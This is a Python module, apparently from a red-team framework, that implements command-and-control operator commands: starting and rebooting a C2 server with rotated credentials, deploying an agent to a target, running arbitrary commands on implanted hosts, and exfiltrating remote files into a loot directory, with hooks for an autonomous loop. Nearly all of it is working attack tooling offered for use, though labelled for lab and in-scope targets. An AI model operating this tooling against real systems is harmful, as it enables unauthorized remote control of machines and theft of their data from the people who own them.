"""C2 session CommandSet — headless server, agent deploy, exec, loot.

Every command is non-interactive and loop-routable: explicit arguments,
JSON-able results on stdout, staged artefacts under ``sessions/``.
Lab and in-scope targets only.
"""

from __future__ import annotations

import json
import time
from pathlib import Path
from typing import Any

import cmd2
import requests

from cli.commands._base import LazyOwnCommandSet
from utils import print_error, print_msg, print_warn

CATEGORY = "10. Command & Control"
_BASE_DIR = Path(__file__).resolve().parent.parent.parent
_CHILD_CREDS_POLL_SEC = 10


def _creds_from_credentials_file() -> tuple[str, str]:
    """Parse the USERNAME=/PASSWORD= pair from ``.c2_credentials.txt``.

    Returns:
        ``(user, password)`` or ``("", "")`` when unreadable.
    """
    try:
        text = (_BASE_DIR / ".c2_credentials.txt").read_text(encoding="utf-8")
    except OSError:
        return "", ""
    user = password = ""
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line.startswith("USERNAME="):
            user = line.split("=", 1)[1].strip()
        elif line.startswith("PASSWORD="):
            password = line.split("=", 1)[1].strip()
    return user, password


def _creds_from_server_log() -> tuple[str, str]:
    """Parse the latest live operator pair the C2 child logged at boot.

    The child logs ``Username:``/``Password:`` after any boot rotation
    (``rotate_c2_creds_on_boot``), which makes the log the only always-
    correct source of the live pair.

    Returns:
        ``(user, password)`` or ``("", "")`` when absent.
    """
    log_file = _BASE_DIR / "sessions" / "c2_server.log"
    try:
        lines = log_file.read_text(encoding="utf-8", errors="replace").splitlines()[-5000:]
    except OSError:
        return "", ""
    user = password = ""
    for raw_line in lines:
        clean = raw_line.strip()
        if "Username:" in clean:
            user = clean.split("Username:", 1)[1].strip()
        elif "Password:" in clean:
            password = clean.split("Password:", 1)[1].strip()
    return user, password


def _cached_session_token() -> str:
    """Return the cached backend session token, empty when unavailable.

    Reads ``sessions/.c2_token`` (written by ``c2token``). When the gate
    requires the token on ``/api/*``, every CLI call attaches it.

    Returns:
        The cached token string, or ``""``.
    """
    try:
        data = json.loads(_token_cache_path().read_text())
        return str(data.get("token", "") or "")
    except (OSError, json.JSONDecodeError, ValueError):
        return ""


def _credentials_work(srv, user: str, password: str) -> bool:
    """Check one operator pair against the live C2 API.

    Args:
        srv: The :class:`modules.c2_agent.C2Server` handle (port reused).
        user: Candidate username.
        password: Candidate password.

    Returns:
        True when the pair authenticates against ``/api/listeners``.
    """
    import base64 as _b64
    import ssl as _ssl
    import urllib.request as _rq

    hosts = ["127.0.0.1"]
    try:
        lhost = str(json.loads((_BASE_DIR / "payload.json").read_text()).get("lhost", "") or "")
        if lhost and lhost not in hosts:
            hosts.append(lhost)
    except (json.JSONDecodeError, OSError):
        pass
    token = _b64.b64encode(f"{user}:{password}".encode()).decode()
    context = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
    context.check_hostname = False
    context.verify_mode = _ssl.CERT_NONE
    opener = _rq.build_opener(_rq.ProxyHandler({}), _rq.HTTPSHandler(context=context))
    session_token = _cached_session_token()
    for host in hosts:
        headers = {"Authorization": f"Basic {token}"}
        if session_token:
            headers["X-LazyOwn-Token"] = session_token
        request = _rq.Request(
            f"https://{host}:{srv.port}/api/listeners",
            headers=headers,
        )
        try:
            with opener.open(request, timeout=5) as response:
                if response.status == 200:
                    return True
        except Exception:
            continue
    return False


def _adopt_child_credentials(srv) -> None:
    """Adopt the boot-rotated operator pair the C2 child persisted.

    When ``rotate_c2_creds_on_boot`` is enabled the child process rotates
    the pair AFTER boot; parent-side stores (c2_lab.json, listeners) must
    adopt the live pair or every authenticated call 401s. The candidate
    from ``.c2_credentials.txt`` is verified against the API first; when
    it fails the child's boot log (last ``Username:``/``Password:`` pair)
    wins.

    Args:
        srv: The :class:`modules.c2_agent.C2Server` handle to update.
    """
    deadline = _CHILD_CREDS_POLL_SEC
    while deadline > 0:
        candidates = [_creds_from_credentials_file(), _creds_from_server_log()]
        for user, password in candidates:
            if user and password and _credentials_work(srv, user, password):
                srv.user, srv.password = user, password
                return
        time.sleep(1)
        deadline -= 1


def _lab_auth() -> tuple[str, str, int, int]:
    """Return (user, password, https_port, http_port) for the lab C2.

    Prefers ``sessions/c2_lab.json`` (written by ``c2_server start``)
    so lab runs never touch the operator's ``payload.json`` credentials.
    """
    lab_file = _BASE_DIR / "sessions" / "c2_lab.json"
    if lab_file.exists():
        try:
            data = json.loads(lab_file.read_text())
            return (
                str(data.get("user", "")),
                str(data.get("password", "")),
                int(data.get("https_port", 4444)),
                int(data.get("http_port", 8080)),
            )
        except (json.JSONDecodeError, OSError, ValueError, KeyError):
            pass
    try:
        payload = json.loads((_BASE_DIR / "payload.json").read_text())
    except (json.JSONDecodeError, OSError):
        payload = {}
    return (
        str(payload.get("c2_user", "")),
        str(payload.get("c2_pass", "")),
        int(payload.get("c2_port", 4444)),
        8080,
    )


def _fresh_lab_creds() -> tuple[str, str]:
    """Generate fully random lab operator credentials (no fixed affixes)."""
    import secrets as _secrets
    import string as _string

    alphabet = _string.ascii_letters + _string.digits
    user = "".join(_secrets.choice(_string.ascii_lowercase + _string.digits) for _ in range(12))
    password = "".join(_secrets.choice(alphabet) for _ in range(20))
    return user, password


def _token_cache_path() -> Path:
    """Resolve the session-token cache file.

    Returns:
        Path of ``sessions/.c2_token``.
    """
    return _BASE_DIR / "sessions" / ".c2_token"


def _exchange_c2_session_token(user: str, password: str, port: int) -> tuple[str, float]:
    """Exchange C2 credentials for the backend session token.

    Args:
        user: C2 operator username.
        password: C2 operator password.
        port: HTTPS port of the C2 web API.

    Returns:
        ``(token, expires_at)``; empty token when the gate is off or
        the C2 is unreachable.
    """
    import ssl as _ssl
    import urllib.request as _urllib

    url = f"https://127.0.0.1:{port}/api/auth/token"
    import base64 as _b64

    basic = _b64.b64encode(f"{user}:{password}".encode()).decode()
    req = _urllib.Request(
        url,
        data=b"{}",
        headers={"Authorization": f"Basic {basic}", "Content-Type": "application/json"},
        method="POST",
    )
    context = _ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = _ssl.CERT_NONE
    context.minimum_version = _ssl.TLSVersion.TLSv1_2
    try:
        with _urllib.urlopen(req, context=context, timeout=10) as resp:
            payload = json.loads(resp.read().decode())
        return str(payload.get("token", "")), float(payload.get("expires_at", 0))
    except Exception:
        return "", 0.0


def _server(user: str = "", password: str = "", port: int = 0):
    """Build a C2Server bound to lab auth (generates lab creds when needed)."""
    from modules.c2_agent import C2Server

    lab_file = _BASE_DIR / "sessions" / "c2_lab.json"
    if not user or not password:
        if lab_file.exists():
            try:
                data = json.loads(lab_file.read_text())
                user = user or str(data.get("user", ""))
                password = password or str(data.get("password", ""))
            except (json.JSONDecodeError, OSError):
                pass
    if not user or not password:
        user, password = _fresh_lab_creds()
    return C2Server(port=port or 4444, user=user, password=password)


def _tls_verify():
    """Resolve TLS verification for CLI-to-C2 requests.

    Pins the repository ``cert.pem`` (the C2's own self-signed CA) when
    present so the operator channel authenticates the server; falls back
    to disabled verification with a warning only when no certificate is
    available to pin.

    Returns:
        The ``verify`` argument accepted by ``requests``.
    """
    cert_path = _BASE_DIR / "cert.pem"
    if cert_path.is_file():
        return str(cert_path)
    print_warn("TLS verification disabled: no cert.pem to pin. Set c2_tls_verify in payload.json")
    return False


def _issue(client_id: str, command: str, auth: tuple[str, str], https_port: int) -> bool:
    """POST one command to the C2 issue endpoint (no prompts, ever)."""
    verify = _tls_verify()
    hosts: list[str] = []
    try:
        payload = json.loads((_BASE_DIR / "payload.json").read_text())
        bind = str(payload.get("c2_bind_address", "") or "").strip()
        if bind and bind not in ("0.0.0.0", "::", "*"):
            hosts.append(bind)
        lhost = str(payload.get("lhost", "") or "")
        if lhost and lhost not in hosts:
            hosts.append(lhost)
    except (json.JSONDecodeError, OSError):
        pass
    for fallback in ("127.0.0.1",):
        if fallback not in hosts:
            hosts.append(fallback)
    for host in hosts:
        try:
            session = requests.Session()
            session.trust_env = False
            resp = session.post(
                f"https://{host}:{https_port}/issue_command",
                auth=auth,
                data={"client_id": client_id, "command": command},
                verify=verify,
                timeout=15,
            )
            if resp.status_code in (200, 302):
                return True
        except Exception:
            continue
    return False


class C2SessionCommandSet(LazyOwnCommandSet):
    """Headless C2 lifecycle + session ops: server, deploy, exec, loot."""

    phase = "c2"
    category = CATEGORY

    @cmd2.with_category(CATEGORY)
    def do_c2_server(self, line: str):
        """Manage the headless C2 server (lab use).

        Usage:
            c2_server start [--port 4444] [--http-port 8080]
            c2_server status
            c2_server stop
        """
        import sys

        sys.path.insert(0, str(_BASE_DIR / "modules"))

        parts = (line or "").strip().split()
        action = parts[0].lower() if parts else "status"
        flags = {p[2:]: True for p in parts if p.startswith("--")}
        _ = flags
        port = 4444
        http_port = 8080
        for i, part in enumerate(parts):
            if part == "--port" and i + 1 < len(parts):
                port = int(parts[i + 1])
            if part == "--http-port" and i + 1 < len(parts):
                http_port = int(parts[i + 1])
        user, password, saved_https, saved_http = _lab_auth()
        srv = _server(user, password, port or saved_https)
        if action == "start":
            result = srv.start()
            print_msg(f"C2 server: {result}")
            if result.get("started") or result.get("running"):
                _adopt_child_credentials(srv)
                lab = _BASE_DIR / "sessions" / "c2_lab.json"
                try:
                    stored = json.loads(lab.read_text()) if lab.exists() else {}
                except (json.JSONDecodeError, OSError):
                    stored = {}
                stored.update(
                    {"user": srv.user, "password": srv.password, "https_port": srv.port, "http_port": http_port}
                )
                lab.write_text(json.dumps(stored, indent=2), encoding="utf-8")
                http_result = srv.ensure_http_listener(http_port, (srv.user, srv.password))
                print_msg(f"Lab HTTP listener: {http_result.get('ok')}")
            return
        if action == "stop":
            print_msg(f"C2 server: {srv.stop()}")
            return
        status = srv.status()
        try:
            lab_data: Any = json.loads((_BASE_DIR / "sessions" / "c2_lab.json").read_text())
            status["live_user"] = lab_data.get("user", "")
        except (json.JSONDecodeError, OSError):
            pass
        print_msg(f"C2 server: {status}")

    @cmd2.with_category(CATEGORY)
    def do_c2_reboot(self, line: str):
        """Restart the headless C2 server with ROTATED operator credentials.

        Usage:
            c2_reboot [--port 4444] [--http-port 8080]

        Stops the running server (when present), generates fresh lab
        operator credentials, boots a new instance, re-attaches the lab
        HTTP listener, and syncs every store (.c2_credentials.txt,
        sessions/c2_lab.json, shell payload on next boot). Prints the
        dashboard URLs, the new login, listener ports, AES key state
        and pid. Non-interactive and loop-routable.

        Note: ``c2_server start`` instead keeps existing credentials so
        live agents stay valid; ``c2_reboot`` always rotates.
        """
        import sys
        import time as _time

        sys.path.insert(0, str(_BASE_DIR / "modules"))

        parts = (line or "").strip().split()
        port = 4444
        http_port = 8080
        for i, part in enumerate(parts):
            if part == "--port" and i + 1 < len(parts):
                try:
                    port = int(parts[i + 1])
                except ValueError:
                    pass
            if part == "--http-port" and i + 1 < len(parts):
                try:
                    http_port = int(parts[i + 1])
                except ValueError:
                    pass
        from modules.c2_agent import C2Server

        user, password = _fresh_lab_creds()
        srv = C2Server(port=port, user=user, password=password)
        stopped = srv.stop()
        print_msg(f"C2 stop: {stopped}")
        for _ in range(10):
            if srv.status().get("running") is not True:
                break
            _time.sleep(1)
        started = srv.start()
        print_msg(f"C2 start: {started}")
        if not started.get("started"):
            print_error("C2 reboot failed: server did not come back. See sessions/c2_server.log.")
            return
        _adopt_child_credentials(srv)
        lab = _BASE_DIR / "sessions" / "c2_lab.json"
        try:
            stored = json.loads(lab.read_text()) if lab.exists() else {}
        except (json.JSONDecodeError, OSError):
            stored = {}
        stored.update({"user": srv.user, "password": srv.password, "https_port": srv.port, "http_port": http_port})
        lab.write_text(json.dumps(stored, indent=2), encoding="utf-8")
        http_result = srv.ensure_http_listener(http_port, (srv.user, srv.password))
        try:
            with open(_BASE_DIR / ".c2_credentials.txt", encoding="utf-8") as fh:
                creds_file = fh.read().strip()
        except OSError:
            creds_file = ""
        try:
            payload = json.loads((_BASE_DIR / "payload.json").read_text())
            lhost = str(payload.get("lhost", "") or "127.0.0.1")
            key_present = bool((_BASE_DIR / "sessions" / "key.aes").exists())
        except (json.JSONDecodeError, OSError):
            lhost = "127.0.0.1"
            key_present = False
        print_msg("C2 reboot complete:")
        print_msg(f"  dashboard (https): https://{lhost}:{srv.port}/login")
        print_msg(f"  agent channel (http): http://{lhost}:{http_port}/  listener_ok={http_result.get('ok')}")
        print_msg(f"  username: {srv.user}")
        print_msg(f"  password: {srv.password}")
        print_msg(f"  pid: {started.get('pid')}  aes_key_on_disk: {key_present}")
        if creds_file:
            print_msg("  .c2_credentials.txt synced")
        print_warn("Rotate these credentials after the lab with a fresh c2_server start.")

    @cmd2.with_category(CATEGORY)
    def do_c2_deploy(self, line: str):
        """Deploy the malleable agent to a lab target (needs root shell primitive).

        Usage:
            c2_deploy <target> [--sleep 10] [--privilege lowpriv|root]
        """
        parts = (line or "").strip().split()
        target = parts[0] if parts else (self.params.get("rhost", "") or "")
        sleep = 25
        privilege = "lowpriv"
        for i, part in enumerate(parts):
            if part == "--sleep" and i + 1 < len(parts):
                try:
                    sleep = max(10, min(int(parts[i + 1]), 120))
                except ValueError:
                    pass
            if part == "--privilege" and i + 1 < len(parts):
                privilege = str(parts[i + 1]).strip().lower()
        if privilege not in ("lowpriv", "root"):
            print_error(f"Unknown privilege: {privilege} (use lowpriv|root)")
            return
        if not target:
            print_error("Usage: c2_deploy <target> [--sleep 10] [--privilege lowpriv|root]")
            return
        import sys

        sys.path.insert(0, str(_BASE_DIR / "modules"))
        from modules.c2_agent import deploy

        user, _, https_port, http_port = _lab_auth()
        _ = (user, https_port)
        try:
            payload = json.loads((_BASE_DIR / "payload.json").read_text())
        except (json.JSONDecodeError, OSError):
            payload = {}
        c2_base = f"http://{payload.get('lhost', '127.0.0.1')}:{http_port}"
        result = deploy(
            target,
            c2_base,
            route=str(payload.get("c2_malleable_route", "/") or "/"),
            lhost="172.17.0.1",
            sleep=sleep,
            privilege=privilege,
        )
        print_msg(
            f"Deploy: client={result.get('client_id')} privilege={result.get('privilege', privilege)} "
            f"via={result.get('via')} size_ok={result.get('size_ok')} running={result.get('agent_running')}"
        )

    @cmd2.with_category(CATEGORY)
    def do_c2_exec(self, line: str):
        """Run one command on a live C2 session and print its answer.

        Usage:
            c2_exec <client_id> <command...> [--timeout 60]
        """
        parts = (line or "").strip().split()
        if len(parts) < 2:
            print_error("Usage: c2_exec <client_id> <command...> [--timeout 60]")
            return
        import sys

        sys.path.insert(0, str(_BASE_DIR / "modules"))
        from modules.c2_agent import validate_client_id, wait_record

        try:
            client_id = validate_client_id(parts[0])
        except ValueError as exc:
            print_error(str(exc))
            return
        timeout = 60
        args: list[str] = []
        skip_next = False
        for i, part in enumerate(parts[1:]):
            if skip_next:
                skip_next = False
                continue
            if part == "--timeout" and i + 1 < len(parts[1:]):
                try:
                    timeout = max(5, min(int(parts[1:][i + 1]), 300))
                except ValueError:
                    pass
                skip_next = True
                continue
            args.append(part)
        command = " ".join(args)
        user, password, https_port, _ = _lab_auth()
        if not _issue(client_id, command, (user, password), https_port):
            print_error(f"Could not issue command to {client_id} (C2 unreachable?).")
            return
        row = wait_record(client_id, command, timeout=timeout)
        if row is None:
            print_warn(f"No answer from {client_id} within {timeout}s (agent idle or dead).")
            return
        print_msg(f"[{client_id}] {command}\n{row.get('output', '')[:4000]}")

    @cmd2.with_category(CATEGORY)
    def do_c2token(self, line: str):
        """Exchange C2 credentials for the backend session token.

        The token authenticates C2 API requests on top of Basic auth
        (estorides-style gate). Cached owner-only in sessions/.c2_token
        so MCP and CLI clients reuse it until it expires.

        Usage:
            c2token [--port <https_port>]
        """
        args = (line or "").strip().split()
        port = 0
        if "--port" in args:
            idx = args.index("--port")
            if idx + 1 < len(args):
                try:
                    port = int(args[idx + 1])
                except ValueError:
                    print_error(f"Invalid port {args[idx + 1]!r}.")
                    return
        _, _, https_port, _ = _lab_auth()
        port = port or https_port
        user, password, saved_https, _ = _lab_auth()
        if not user or not password:
            print_error("No C2 credentials found (payload.json c2_user/c2_pass or sessions/c2_lab.json).")
            return
        token, expires_at = _exchange_c2_session_token(user, password, port or saved_https)
        if not token:
            print_warn("Token exchange failed: C2 unreachable or token gate disabled (c2_token_auth_enabled).")
            return
        cache = _token_cache_path()
        try:
            import os as _os

            fd = _os.open(cache, _os.O_WRONLY | _os.O_CREAT | _os.O_TRUNC, 0o600)
            try:
                _os.write(fd, json.dumps({"token": token, "expires_at": expires_at}).encode())
            finally:
                _os.close(fd)
        except OSError as exc:
            print_warn(f"Could not cache the token: {exc}")
        print_msg(f"Session token cached in {cache} (expires {expires_at:.0f}).")

    @cmd2.with_category(CATEGORY)
    def do_c2_loot(self, line: str):
        """Exfiltrate a remote file through a live C2 session into sessions/loot/.

        Usage:
            c2_loot <client_id> <remote-path> [--timeout 90]
        """
        parts = (line or "").strip().split()
        if len(parts) < 2:
            print_error("Usage: c2_loot <client_id> <remote-path> [--timeout 90]")
            return
        import sys

        sys.path.insert(0, str(_BASE_DIR / "modules"))
        from modules.c2_agent import validate_client_id, wait_record

        try:
            client_id = validate_client_id(parts[0])
        except ValueError:
            from modules.c2_agent import client_id_for

            client_id = client_id_for(parts[0])
        remote = parts[1]
        if ".." in remote or "\x00" in remote:
            print_error("Refusing path with traversal characters.")
            return
        timeout = 90
        for i, part in enumerate(parts):
            if part == "--timeout" and i + 1 < len(parts):
                try:
                    timeout = max(10, min(int(parts[i + 1]), 300))
                except ValueError:
                    pass
        user, password, https_port, _ = _lab_auth()
        command = f"upload:{remote}"
        if not _issue(client_id, command, (user, password), https_port):
            print_error(f"Could not issue command to {client_id} (C2 unreachable?).")
            return
        row = wait_record(client_id, command, timeout=timeout)
        if row is None:
            print_warn(f"No answer from {client_id} within {timeout}s.")
            return
        print_msg(f"Loot reply: {row.get('output', '')[:200]}")
        uploads = _BASE_DIR / "sessions" / "uploads"
        loot_dir = _BASE_DIR / "sessions" / "loot"
        loot_dir.mkdir(parents=True, exist_ok=True)
        basename = Path(remote).name or "loot.bin"
        candidates = sorted(uploads.glob("*"), key=lambda p: p.stat().st_mtime, reverse=True)
        staged = None
        for candidate in candidates[:5]:
            if candidate.is_file() and candidate.name in (basename, "archivo_recibido.bin"):
                staged = candidate
                break
        if staged is None and candidates:
            staged = candidates[0]
        if staged is None:
            print_warn("Agent replied but no file landed in sessions/uploads/ yet.")
            return
        dest = loot_dir / f"{Path(remote).name or 'loot'}_{client_id}.txt"
        dest.write_bytes(staged.read_bytes())
        manifest = loot_dir / "manifest.jsonl"
        with manifest.open("a", encoding="utf-8") as fh:
            fh.write(
                json.dumps(
                    {
                        "client_id": client_id,
                        "remote": remote,
                        "local": str(dest),
                        "bytes": dest.stat().st_size,
                        "at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                    }
                )
                + "\n"
            )
        print_msg(f"Loot staged: {dest} ({dest.stat().st_size} bytes)")
        try:
            import sys as _sys

            _sys.path.insert(0, str(_BASE_DIR / "modules"))
            from modules.c2_surfaces import append_note as _append_note
            from modules.c2_surfaces import register_loot_event as _register_event

            _append_note(f"LOOT {client_id}:{remote} -> {dest} ({dest.stat().st_size} bytes)")
            _register_event(
                f"loot_{client_id}",
                f"sessions/loot/*{client_id}*",
                f"Exfiltrated artefacts from {client_id} (autonomous loop)",
            )
        except Exception:
            pass
